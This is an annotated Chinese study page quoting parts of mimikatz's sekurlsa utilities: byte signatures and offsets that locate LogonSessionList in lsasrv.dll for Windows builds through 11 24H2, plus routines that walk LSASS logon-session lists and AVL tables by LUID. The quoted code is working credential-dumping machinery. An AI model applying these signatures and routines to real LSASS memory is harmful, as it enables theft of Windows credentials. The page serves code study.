# utils：用特征码定位 `LogonSessionList`、按 LUID 取会话、AVL 表查找的拆解注释

- 上游位置：`mimikatz/`，即 <https://github.com/gentilkiwi/mimikatz> 提交 `7663c7cad24c964beb4e6601b7559388ac65edd4`，CC BY 4.0，作者 Benjamin Delpy（gentilkiwi），取得日期 2026-12-20。
- 对应原文：[上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c](../上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c)。
- 代码围栏为上游节选，行号指原文文件；以 `// 【注】` 开头的整行或行尾注释为本库补写，其余字符未改动。未编译或运行。
- 下文的“读”全部指 mimikatz 通过 `cLsass->hLsassMem` 对 LSASS 进程内存的读取（`kull_m_memory_copy`），不是读取本进程地址。

## 1. `LsaSrvReferences`：每个 Windows 构建号一套特征码与偏移

`lsasrv.dll` 里维护全局链表头 `LogonSessionList` 与计数 `LogonSessionListCount`。mimikatz 在 `lsasrv.dll` 镜像里搜索一段自变量指令，再按每条构建对应的 `{off0, off1}` 从命中点推算这两个全局变量的地址。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c:13-43（x64）
BYTE PTRN_WIN5_LogonSessionList[]	= {0x4c, 0x8b, 0xdf, 0x49, 0xc1, 0xe3, 0x04, 0x48, 0x8b, 0xcb, 0x4c, 0x03, 0xd8};
BYTE PTRN_WN60_LogonSessionList[]	= {0x33, 0xff, 0x45, 0x85, 0xc0, 0x41, 0x89, 0x75, 0x00, 0x4c, 0x8b, 0xe3, 0x0f, 0x84};
BYTE PTRN_WN61_LogonSessionList[]	= {0x33, 0xf6, 0x45, 0x89, 0x2f, 0x4c, 0x8b, 0xf3, 0x85, 0xff, 0x0f, 0x84};
BYTE PTRN_WN63_LogonSessionList[]	= {0x8b, 0xde, 0x48, 0x8d, 0x0c, 0x5b, 0x48, 0xc1, 0xe1, 0x05, 0x48, 0x8d, 0x05};
BYTE PTRN_WN6x_LogonSessionList[]	= {0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74};
BYTE PTRN_WN1703_LogonSessionList[]	= {0x33, 0xff, 0x45, 0x89, 0x37, 0x48, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74};
BYTE PTRN_WN1803_LogonSessionList[] = {0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74};
BYTE PTRN_WN11_LogonSessionList[]	= {0x45, 0x89, 0x34, 0x24, 0x4c, 0x8b, 0xff, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74};
BYTE PTRN_WN11_22H2_LogonSessionList[]	= {0x45, 0x89, 0x37, 0x4c, 0x8b, 0xf7, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x0f, 0x84};
BYTE PTRN_WN11_24H2_LogonSessionList[] = { 0x45, 0x89, 0x34, 0x24, 0x8b, 0xfb, 0x45, 0x85, 0xc0, 0x0f, 0x84, 0xaa };
// approach 2
// BYTE PTRN_WN11_24H2_LogonSessionList[] = { 0x33, 0xd2, 0x48, 0xf7, 0xf1, 0x8b, 0xda, 0x48, 0x8d, 0x04, 0x5b, 0x48, 0xc1, 0xe0, 0x05 };

KULL_M_PATCH_GENERIC LsaSrvReferences[] = {
	{KULL_M_WIN_BUILD_XP,		{sizeof(PTRN_WIN5_LogonSessionList),	PTRN_WIN5_LogonSessionList},	{0, NULL}, {-4,   0}},
	{KULL_M_WIN_BUILD_2K3,		{sizeof(PTRN_WIN5_LogonSessionList),	PTRN_WIN5_LogonSessionList},	{0, NULL}, {-4, -45}},
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WN60_LogonSessionList),	PTRN_WN60_LogonSessionList},	{0, NULL}, {21,  -4}},
	{KULL_M_WIN_BUILD_7,		{sizeof(PTRN_WN61_LogonSessionList),	PTRN_WN61_LogonSessionList},	{0, NULL}, {19,  -4}},
	{KULL_M_WIN_BUILD_8,		{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {16,  -4}},
	{KULL_M_WIN_BUILD_BLUE,		{sizeof(PTRN_WN63_LogonSessionList),	PTRN_WN63_LogonSessionList},	{0, NULL}, {36,  -6}},
	{KULL_M_WIN_BUILD_10_1507,	{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {16,  -4}},
	{KULL_M_WIN_BUILD_10_1703,	{sizeof(PTRN_WN1703_LogonSessionList),	PTRN_WN1703_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_10_1803,	{sizeof(PTRN_WN1803_LogonSessionList),	PTRN_WN1803_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_10_1903,	{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_2022,		{sizeof(PTRN_WN11_LogonSessionList),	PTRN_WN11_LogonSessionList},	{0, NULL}, {24,  -4}},
	{KULL_M_WIN_BUILD_11_22H2,	{sizeof(PTRN_WN11_22H2_LogonSessionList), PTRN_WN11_22H2_LogonSessionList},	{0, NULL}, {27,  -4}},
	{KULL_M_WIN_BUILD_11_24H2,	{sizeof(PTRN_WN11_24H2_LogonSessionList), PTRN_WN11_24H2_LogonSessionList},	{0, NULL}, {34,  -16}},
	// approach 2
	// {KULL_M_WIN_BUILD_11_24H2,	{sizeof(PTRN_WN11_24H2_LogonSessionList), PTRN_WN11_24H2_LogonSessionList},	{0, NULL}, {58,  -4}},
};
```

【注】`off0` 指向 `LogonSessionList` 的引用（在 x64 上是 `lea/mov` 指令中的 RIP 位移字段），`off1` 指向 `LogonSessionListCount`（旧系统可为 `-4` 之类的负数，指向命中点之前；`off1=0` 时 `search_generic` 仍会处理但结果落在同一点附近）。`KULL_M_WIN_BUILD_BLUE` 即 Windows 8.1；`2022` 指 Server 2022（Build 20348，与 Win10 1903 起的特征相近但指令不同）。末尾注释掉的 `approach 2` 是作者保留的备选特征码与偏移，未启用。特征码是 `lsasrv.dll` 中 `LsaInitializeProtectedMemory`/`LsaCreateLogonSession` 一类函数里的若干条指令；Windows 累积更新常改动它们，所以每加一个新构建就要新增一行。

## 2. 入口 `kuhl_m_sekurlsa_utils_search`：先通用解析，24H2 起再做一次直接寻址覆盖

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c:70-99
BOOL kuhl_m_sekurlsa_utils_search(PKUHL_M_SEKURLSA_CONTEXT cLsass, PKUHL_M_SEKURLSA_LIB pLib)
{
	PVOID* pLogonSessionListCount = (cLsass->osContext.BuildNumber < KULL_M_WIN_BUILD_2K3) ? NULL : ((PVOID*)
		&LogonSessionListCount);
	BOOL result = kuhl_m_sekurlsa_utils_search_generic(cLsass, pLib, LsaSrvReferences, ARRAYSIZE(LsaSrvReferences),
		(PVOID*)&LogonSessionList, pLogonSessionListCount, NULL, NULL);
	if (result && cLsass->osContext.BuildNumber >= KULL_M_WIN_BUILD_11_24H2)
	{
		KULL_M_MEMORY_SEARCH sMemory = { {{pLib->Informations.DllBase.address, cLsass->hLsassMem},
		pLib->Informations.SizeOfImage}, NULL };
		KULL_M_MEMORY_ADDRESS aLocal = { NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE };
		PKULL_M_PATCH_GENERIC ref = kull_m_patch_getGenericFromBuild(LsaSrvReferences, ARRAYSIZE(LsaSrvReferences),
			cLsass->osContext.BuildNumber);
		if (ref)
		{
			aLocal.address = ref->Search.Pattern;
			if (kull_m_memory_search(&aLocal, ref->Search.Length, &sMemory, FALSE))
			{
				LONG disp;
				KULL_M_MEMORY_ADDRESS aSrc = { (PBYTE)sMemory.result + ref->Offsets.off0, cLsass->hLsassMem };
				aLocal.address = &disp;
				if (kull_m_memory_copy(&aLocal, &aSrc, sizeof(LONG)))
				{
					LogonSessionList = (PLIST_ENTRY)((PBYTE)pLib->Informations.DllBase.address + disp);
				}
			}
		}
	}
	return result;
}
```

【注】24H2（`KULL_M_WIN_BUILD_11_24H2`）的差异用 `>= 10.0.26100` 判断：通用路径仍先跑一遍（`result` 是否 `TRUE` 取决于它），但对 24H2 再按 `{off0=34}` 读一个 32 位 `disp`，**直接**把 `lsasrv.dll` 基址加上 `disp` 当作 `LogonSessionList` 的地址——不再像 x64 通用路径那样把 `disp` 当成 RIP 相对位移再加 `sizeof(LONG)`。即 24H2 上该处是相对模块基址的绝对 RVA 表项，而不是一条指令里的 RIP 相对寻址。若这一步读失败，保留的是通用路径的结果。`KULL_M_WIN_BUILD_2K3` 之前没有 `LogonSessionListCount`，传 `NULL` 给 `search_generic` 的 `genericPtr1`。

## 3. 通用实现 `search_generic`：x64 的 RIP 相对位移换算

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c:102-129（节选：函数头与 genericPtr 分支）
BOOL kuhl_m_sekurlsa_utils_search_generic(PKUHL_M_SEKURLSA_CONTEXT cLsass, PKUHL_M_SEKURLSA_LIB pLib, PKULL_M_PATCH_GENERIC generics, SIZE_T cbGenerics, PVOID * genericPtr, PVOID * genericPtr1, PVOID * genericPtr2, PLONG genericOffset1)
{
	KULL_M_MEMORY_ADDRESS aLsassMemory = {NULL, cLsass->hLsassMem}, aLocalMemory = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};
	KULL_M_MEMORY_SEARCH sMemory = {{{pLib->Informations.DllBase.address, cLsass->hLsassMem}, pLib->Informations.SizeOfImage}, NULL};
	PKULL_M_PATCH_GENERIC currentReference;
	#if defined(_M_X64)
		LONG offset;
	#endif
	if(currentReference = kull_m_patch_getGenericFromBuild(generics, cbGenerics, cLsass->osContext.BuildNumber))
	{
		aLocalMemory.address = currentReference->Search.Pattern;
		if(kull_m_memory_search(&aLocalMemory, currentReference->Search.Length, &sMemory, FALSE))
		{
			aLsassMemory.address = (PBYTE) sMemory.result + currentReference->Offsets.off0; // optimize one day
			if(genericOffset1)
				*genericOffset1 = currentReference->Offsets.off1;
		#if defined(_M_ARM64)
			*genericPtr = kull_m_memory_arm64_getRealAddress(&aLsassMemory, currentReference->Offsets.armOff0); // TODO:ARM64
			pLib->isInit = (*genericPtr) ? TRUE : FALSE;
		#elif defined(_M_X64)
			aLocalMemory.address = &offset;
			if(pLib->isInit = kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(LONG)))
			{
				*genericPtr = ((PBYTE)aLsassMemory.address + sizeof(LONG) + offset);
			}
		#elif defined(_M_IX86)
			aLocalMemory.address = genericPtr;
			pLib->isInit = kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(PVOID));
		#endif
			...
		}
	}
	return pLib->isInit;
}
```

【注】x64 的换算：`aLsassMemory.address` 是指令内 4 字节位移字段的地址，`offset` 读出的就是该位移，目标是“下一条指令”的地址加位移，所以是 `+ sizeof(LONG) + offset`（`.c:127`）。`search_generic` 依次处理 `genericPtr`/`genericPtr1`/`genericPtr2` 三个输出（对应 `off0`/`off1`/`off2`），每处理一个都把 `pLib->isInit` 覆写一次；x86 上这些指令是绝对地址，直接把 4 字节读到输出里。`kull_m_memory_search` 的最后一个参数 `FALSE` 表示不要求“搜索结果落在 PE 首部/不要求对齐”，`sMemory.result` 是 `lsasrv.dll` 镜像内的匹配地址。

## 4. 链表查找 `pFromLinkedListByLuid`：按 LUID 走 `LIST_ENTRY`

拿到了一个链表的头指针（`LIST_ENTRY`）后，要找一个特定登录会话（`LUID`）的条目：`LUIDoffset` 是该结构中 LUID 字段的字节偏移（MSV1_0 的 `KIWI_MSV1_0_LIST` 有 `LocallyUniqueIdentifier`，WDigest 的 `KIWI_WDIGEST_LIST_ENTRY` 也有），`luidToFind` 是 `pData->LogonId`。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c:173-202
PVOID kuhl_m_sekurlsa_utils_pFromLinkedListByLuid(PKULL_M_MEMORY_ADDRESS pSecurityStruct, ULONG LUIDoffset, PLUID luidToFind)
{
	PVOID resultat = NULL, pStruct;
	KULL_M_MEMORY_ADDRESS data = {&pStruct, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aBuffer = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};

	if(aBuffer.address = LocalAlloc(LPTR, LUIDoffset + sizeof(LUID)))
	{
		if(kull_m_memory_copy(&data, pSecurityStruct, sizeof(PVOID)))
		{
			data.address = pStruct;
			data.hMemory = pSecurityStruct->hMemory;

			while(data.address != pSecurityStruct->address)
			{
				if(kull_m_memory_copy(&aBuffer, &data, LUIDoffset + sizeof(LUID)))
				{
					if(SecEqualLuid(luidToFind, (PLUID) ((PBYTE)(aBuffer.address) + LUIDoffset)))
					{
						resultat = data.address;
						break;
					}
					data.address = ((PLIST_ENTRY) (aBuffer.address))->Flink;
				}
				else break;
			}
		}
		LocalFree(aBuffer.address);
	}
	return resultat;
}
```

【注】`pSecurityStruct` 指向远端一个存放“链表头结点地址”的 8 字节字段（调用方给的是 `LogonSessionList` 及 `KIWI_MSV1_0_LIST_...` 之类的位置）。第一步用 `kull_m_memory_copy(&data, pSecurityStruct, sizeof(PVOID))` 把这 8 字节读进本进程的 `pStruct`，得到头结点地址，然后把 `data.address` 设成它、`data.hMemory` 沿用远端的 `hMemory`。循环每轮读 `LUIDoffset + sizeof(LUID)` 字节进 `aBuffer`（同时含 `LIST_ENTRY.Flink/Blink` 与 LUID），用 `SecEqualLuid` 比较 `aBuffer + LUIDoffset` 处的 LUID；每轮前先比 `data.address != pSecurityStruct->address` 作为终止条件（不相等时继续），读失败即 `break`，这是唯一的兜底。`SecEqualLuid` 比较两个 `LUID` 的 `HighPart/LowPart`。`LUIDoffset` 由调用方按 `FIELD_OFFSET(结构, LocallyUniqueIdentifier)` 传入（例如 WDigest 的 `KIWI_WDIGEST_LIST_ENTRY.LocallyUniqueIdentifier`）。返回的是**远端地址**（`data.address`），不是本地副本。

## 5. AVL 表查找 `pFromAVLByLuid` / `pFromAVLByLuidRec`：Kerberos 与 TS 包的查找

部分 SSP 的全局凭据表不是 `LIST_ENTRY` 链表，而是 `RTL_AVL_TABLE`：`kuhl_m_sekurlsa_kerberos.c:721` 与 `kuhl_m_sekurlsa_tspkg.c:55` 在对应选项下用 `pFromAVLByLuid(&aLsassMemory, ...offsetLuid, pData->LogonId)` 取条目。这里直接在 LSASS 内存中的 `RTL_AVL_TABLE` 上做递归遍历。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c:204-244
PVOID kuhl_m_sekurlsa_utils_pFromAVLByLuid(PKULL_M_MEMORY_ADDRESS pTable, ULONG LUIDoffset, PLUID luidToFind)
{
	PVOID resultat = NULL;
	RTL_AVL_TABLE maTable;
	KULL_M_MEMORY_ADDRESS data = {&maTable, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};

	if(kull_m_memory_copy(&data, pTable, sizeof(RTL_AVL_TABLE)))
	{
		pTable->address = maTable.BalancedRoot.RightChild;
		resultat = kuhl_m_sekurlsa_utils_pFromAVLByLuidRec(pTable, LUIDoffset, luidToFind);
	}
	return resultat;
}

PVOID kuhl_m_sekurlsa_utils_pFromAVLByLuidRec(PKULL_M_MEMORY_ADDRESS pTable, ULONG LUIDoffset, PLUID luidToFind)
{
	PVOID resultat = NULL;
	RTL_AVL_TABLE maTable;
	KULL_M_MEMORY_ADDRESS data = {&maTable, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};

	if(kull_m_memory_copy(&data, pTable, sizeof(RTL_AVL_TABLE)))
	{
		if(pTable->address = maTable.OrderedPointer)
		{
			if(data.address = LocalAlloc(LPTR, LUIDoffset + sizeof(LUID)))
			{
				if(kull_m_memory_copy(&data, pTable, LUIDoffset + sizeof(LUID)))
				{
					if(SecEqualLuid(luidToFind, (PLUID) ((PBYTE) (data.address) + LUIDoffset)))
						resultat = maTable.OrderedPointer;
				}
				LocalFree(data.address);
			}
		}
		if(!resultat && (pTable->address = maTable.BalancedRoot.LeftChild))
			resultat = kuhl_m_sekurlsa_utils_pFromAVLByLuidRec(pTable, LUIDoffset, luidToFind);
		if(!resultat && (pTable->address = maTable.BalancedRoot.RightChild))
			resultat = kuhl_m_sekurlsa_utils_pFromAVLByLuidRec(pTable, LUIDoffset, luidToFind);
	}
	return resultat;
}
```

【注】`RTL_AVL_TABLE` 是 Windows 通用 AVL 表头（`BalancedRoot` 表示根结点，`OrderedPointer` 指向节点的数据）。`pFromAVLByLuid` 读整个表头，从 `BalancedRoot.RightChild` 开始递归（右孩子因 AVL 的哨兵结点设计相当于实际根；`LeftChild` 为 `NULL`/空时跳过）。递归函数：读当前节点表头（这里的“表头”其实是结点结构），先比 `OrderedPointer` 处的 LUID（`LUIDoffset` 处），相符则返回；否则依次递归左孩子、右孩子，单边失败才试另一边（`!resultat`）。`pTable` 是同一个 `KULL_M_MEMORY_ADDRESS` 被复用，所以每次递归结束时 `pTable->address` 已被改写——调用方若还要继续用 `pTable` 必须重新赋值；这里调用方（`msv1_0.c` 的 `enum_cred_callback_std`）只调用一次，无影响。

## 参考

- 机制说明：[机制与源码拆解.md](../机制与源码拆解.md) 第 3、4 节。
- 同批注释：[nt6-LSA内存加密与密钥获取.md](nt6-LSA内存加密与密钥获取.md)、[msv1_0-主凭据结构与版本偏移.md](msv1_0-主凭据结构与版本偏移.md)。
- 上游文件校验见 [上游原文/SHA256SUMS.txt](../上游原文/SHA256SUMS.txt)。
